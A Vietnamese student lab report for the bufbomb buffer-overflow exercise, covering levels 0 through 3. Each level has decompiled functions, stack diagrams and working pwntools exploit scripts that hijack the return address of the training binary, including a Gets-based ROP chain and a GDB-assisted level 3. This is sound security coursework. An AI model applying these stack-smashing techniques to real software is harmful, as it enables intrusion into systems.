# NT209.R11.ANTT.1

# Lab 6.2 - Khai thác bufbomb 

# Nhóm 2

## Danh sách thành viên

1. Cao Nguyễn Bảo Chương - 25520209

2. Nguyễn Nhật Khôi Nguyên - 25521247

3. Lương Công Tiến Sơn - 25521594

---

# Nội dung thực hành

## Level 0

### Decompiled code của hàm `smoke` và `getbuf`

```c
void smoke(void)

{
  puts("Smoke!: You called smoke()");
  validate(0);
                    /* WARNING: Subroutine does not return */
  exit(0);
}

undefined4 getbuf(void)

{
  undefined1 local_4c [72];
  
  Gets(local_4c);
  return 1;
}
```

Mục tiêu: Ghi đè đủ 72 bytes buffer + 4 bytes Saved EBP của hàm mẹ + Địa chỉ của hàm smoke()

### Script khai thác

```python
#!/usr/bin/python3

from pwn import *

p = process(['./bufbomb', '-u', '25521594'])

# Ghi đè 72 bytes buffer + Saved EBP
payload = b'a'*76 

'''
8049bd0b <smoke>:
8049bd0b:	55                   	push   %ebp

Địa chỉ hàm smoke() là 0x8049bd0b
'''
payload += p32(0x8049bd0b)

p.sendlineafter(b'Cookie:', payload)

p.interactive();

```

### Kết quả khai thác

![lvl0](/Lab06/bufbomb/img/lvl0.jpg)

<br>

## Level 1

### Decompiled code của hàm `fizz`

```c
void fizz(int param_1)

{
  if (param_1 == cookie) {
    printf("Fizz!: You called fizz(0x%x)\n",param_1);
    validate(1);
  }
  else {
    printf("Misfire: You called fizz(0x%x)\n",param_1);
  }
                    /* WARNING: Subroutine does not return */
  exit(0);
}
```

Để đạt được mục tiêu gọi hàm `validate()`, ta cần tham số `param_1` có giá trị bằng với `cookie`

`Cookie` của MSSV 25521594 có giá trị là `0x7d4fc878`

![makecookie](/Lab06/bufbomb/img/makecookie.jpg)

Ta cần chuyển luồng điều khiển đến hàm `fizz`, đồng thời cần phải truyền tham số cho hàm này -  giá trị của `cookie`.

Ban đầu stack frame ở hàm `getbuf` sẽ như sau:

```
 ----------------   <--- ESP + 80
|Ret. Addr (test)|
 ----------------   <--- ESP + 76
|    Saved EBP   |
 ----------------   <--- ESP + 72
|                |
|            	 |
|    local_4c    |
|                |
|                |
 ----------------   <--- ESP  				  
```

Ta muốn tạo stack frame như sau:

```
 ----------------   <--- ESP + 88
|     cookie     |
 ----------------   <--- ESP + 84
| Fake Saved EBP |
 ----------------   <--- ESP + 80
|    jmp fizz    |
 ----------------   <--- ESP + 76
| Garbage bytes  |
 ----------------   <--- ESP + 72
|                |
|            	 |
|    local_4c    |
|                |
|                |
 ----------------   <--- ESP  
```

Mục đích là để "tái tạo" một lời gọi hàm `call fizz`:

```
 ----------------   
|     cookie     |  <--- First param (Linux 32-bit)
 ----------------   
| Fake Ret addr. |  <--- After call, return address will be pushed into the stack
 ----------------   
|    jmp fizz    |  <--- ...then the program jumps to the indicated function
 ----------------   
```

Địa chỉ của hàm `fizz()` là `0x8049bd38`

```
8049bd38 <fizz>:
8049bd38:	55                   	push   %ebp
```


### Script khai thác

```python
#!/usr/bin/python3

from pwn import *

p = process(['./bufbomb', '-u', '25521594'])

payload = b'a'*76 + p32(0x8049bd38) + b'a'*4 + p32(0x7d4fc878)

p.sendlineafter(b'Cookie:', payload)

p.interactive()
```

### Kết quả khai thác

![lvl1](/Lab06/bufbomb/img/lvl1.jpg)

<br>

## Level 2

### Decompiled code của hàm `bang`

```c
void bang(void)

{
  if (global_value == cookie) {
    printf("Bang!: You set global_value to 0x%x\n",global_value);
    validate(2);
  }
  else {
    printf("Misfire: global_value = 0x%x\n",global_value);
  }
                    /* WARNING: Subroutine does not return */
  exit(0);
}
```

`global_value` là 1 biến toàn cục 4 bytes, giá trị 0, có địa chỉ là `0x804a1160`:

![global_value](/Lab06/bufbomb/img/symbol_global.jpg)

Nhiệm vụ của ta là thay đổi giá trị của `global_value` thành `cookie`. 

Tài liệu hướng dẫn thực hành có đề cập đến việc chèn bytecode lên stack/vùng nhớ, rồi cho return đến địa chỉ mà ta đã chèn 
bytecode. Tuy nhiên, `checksec` lại báo NX enabled, nên ta không thể dùng đến cách này.

![checksec](/Lab06/bufbomb/img/checksec.jpg)

Ta sẽ tận dụng luôn hàm `Gets` có sẵn trong `bufbomb` để hiện thực hóa mục tiêu.

### Script khai thác

```python
#!/usr/bin/python3

from pwn import *

context.binary = exe = ELF('./bufbomb', checksec=False)

p = process(['./bufbomb', '-u', '25521594'])

# Đè 72 bytes buffer của getbuf() + 4 bytes Saved EBP
payload = b'a'*76

# Ghi đè 4 bytes Ret. Address thành địa chỉ hàm Gets()
payload += p32(exe.sym['Gets'])

# Vì ta mô phỏng một lệnh call Gets, ta cần thêm Return Address ở trên ô nhớ địa chỉ Gets()
# Ta sẽ return đến bang() tại đây
# bang() có địa chỉ là 0x8049bd89
'''
8049bd89 <bang>:
8049bd89:	55                   	push   %ebp
'''
payload += p32(0x8049bd89)

# Cuối cùng là tham số truyền cho Gets(). Ta sẽ truyền địa chỉ của global_value
payload += p32(0x804a1160)

p.sendlineafter(b'Cookie:', payload)

# Đây là khi chương trình đợi input của chúng ta khi nó jump tới hàm Gets() mà ta dựng
# Nhập vào giá trị cookie: 25521594 = 0x7d4fc878
p.sendline(p32(0x7d4fc878))

p.interactive()
```

### Kết quả khai thác

![lvl2](/Lab06/bufbomb/img/lvl2.jpg)

<br>

## Level 3

### Decompiled code hàm `test`

```c
void test(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  
  iVar1 = uniqueval();
                    /* buffer 72 bytes */
  iVar2 = getbuf();
  iVar3 = uniqueval();
  if (iVar3 == iVar1) {
    if (iVar2 == cookie) {
      printf("Boom!: getbuf returned 0x%x\n",iVar2);
      validate(3);
    }
    else {
      printf("Dud: getbuf returned 0x%x\n",iVar2);
    }
  }
  else {
    puts("Sabotaged!: the stack has been corrupted");
  }
  return;
}
```

Hàm `uniqueval()` lấy PID làm seed, random 1 số rồi trả về số ấy.

```c
void uniqueval(void)

{
  uint __seed;
  
  __seed = getpid();
  srandom(__seed);
  random();
  return;
}
```

Vì PID là cố định trong suốt khoảng thời gian chương trình chạy, đồng thời mỗi lần gọi `uniqueval()` thì `srandom(__seed)` 
cũng được gọi lại (reset trạng thái của bộ sinh số ngẫu nhiên về cùng một giá trị seed), 
nên `uniqueval()` sẽ luôn trả về cùng một kết quả ở mỗi lần gọi.

==> Điều kiện `if (iVar3 == iVar1)` luôn đúng

Để vượt qua được level này, giá trị trả về của `getbuf()` phải bằng với `cookie`

```c
iVar2 = getbuf();

if (iVar3 == iVar1) {
  if (iVar2 == cookie) {
    printf("Boom!: getbuf returned 0x%x\n",iVar2);
    validate(3);
  }
```

Nhưng `getbuf()` luôn trả về 1:

```c
undefined4 getbuf(void)

{
  undefined1 local_4c [72];
  
  Gets(local_4c);
  return 1;
}
```

Vậy nên nếu không có can thiệp, `iVar2` sẽ luôn nhận giá trị 1, và điều kiện `== cookie` sẽ không bao giờ đúng.

Nếu như NX disabled, ta chỉ cần chèn 1 vài lệnh assembly là đã có thể thay đổi được `iVar2` về `cookie`. Nhưng khi 
NX enabled, ta cần làm 1 số việc phức tạp hơn:

- Trong stack frame hàm `getbuf`, phải đảm bảo Saved EBP nguyên vẹn;

- Ghi đè được giá trị `iVar2` của hàm `test` sang `cookie`, nhưng vẫn đảm bảo giá trị trả về của lần gọi `uniqueval` đầu tiên không thay đổi, vì 
giá trị này được lưu trên stack frame của hàm `test`.

- Return Address của `getbuf` phải bị ghi đè bằng địa chỉ lệnh ngay dưới lệnh assembly gán giá trị trả về cho `iVar2`, 
nhằm tránh chương trình viết đè lại `iVar2` mà ta đã gán bằng `cookie` trươc đó.

### Script khai thác

Để chạy được script này, cần phải cài `gdbserver`.

```python
#!/usr/bin/python3
from pwn import *

context.binary = exe = ELF('./bufbomb', checksec=False)

p = gdb.debug(
        ['./bufbomb', '-u', '25521594'],
        api=True,
        env={'SHELL': '/bin/sh'},
        gdb_args=['-iex', 'set debuginfod enabled off'],
    )

'''
8049bde4:	55                   	push   %ebp
8049bde5:	89 e5                	mov    %esp,%ebp
8049bde7:	83 ec 18             	sub    $0x18,%esp

EBP của hàm test() được xác định sau khi mov %esp vào $ebp
Đặt breakpoint tại 0x8049bde7 để lưu giá trị này
'''
p.gdb.execute('b*0x8049bde7')
p.gdb.continue_and_wait()
ebp_val = int(p.gdb.parse_and_eval('$ebp'))

'''
8049bdea:	e8 64 04 00 00       	call   8049c253 <uniqueval>
8049bdef:	89 45 f0             	mov    %eax,-0x10(%ebp)

Đặt breakpoint tại 0x8049bdef để lưu giá trị trả về của hàm <uniqueval> 
''' 
p.gdb.execute('b*0x8049bdef')
p.gdb.continue_and_wait()
uniqueval = int(p.gdb.parse_and_eval('$eax'))


'''
Cấu trúc payload:

- Đè buffer 72 bytes trong Gets()

- Giá trị EBP của hàm mẹ test()

- Địa chỉ lệnh ngay sau lệnh lưu giá trị trả về của Gets()

8049bdf7:	89 45 f4             	mov    %eax,-0xc(%ebp) ; <-- Cần né lệnh này, vì ta đã ghi cookie vào -0xc(%ebp) rồi
8049bdfa:	e8 54 04 00 00       	call   8049c253 <uniqueval> ; <-- Break tại đây

- Đè 8 bytes để chạm được tới -0x10(%ebp), vì test() cấp 0x18 bytes ở stack.

8049bde4 <test>:
8049bde4:	55                   	push   %ebp
8049bde5:	89 e5                	mov    %esp,%ebp
8049bde7:	83 ec 18             	sub    $0x18,%esp

- Ghi đè uniqueval gốc vào -0x10(%ebp)

8049bdea:	e8 64 04 00 00       	call   8049c253 <uniqueval>
8049bdef:	89 45 f0             	mov    %eax,-0x10(%ebp)

- Ghi cookie vào -0xc(%ebp)
'''
payload = b'a'*72 + p32(ebp_val) + p32(0x8049bdfa) + b'a'*8 + p32(uniqueval) + p32(0x7d4fc878)

p.sendline(payload)

p.gdb.continue_nowait()

print(p.recvall(timeout=3).decode(errors='ignore'))

```

### Kết quả khai thác

![lvl3](/Lab06/bufbomb/img/lvl3.jpg)
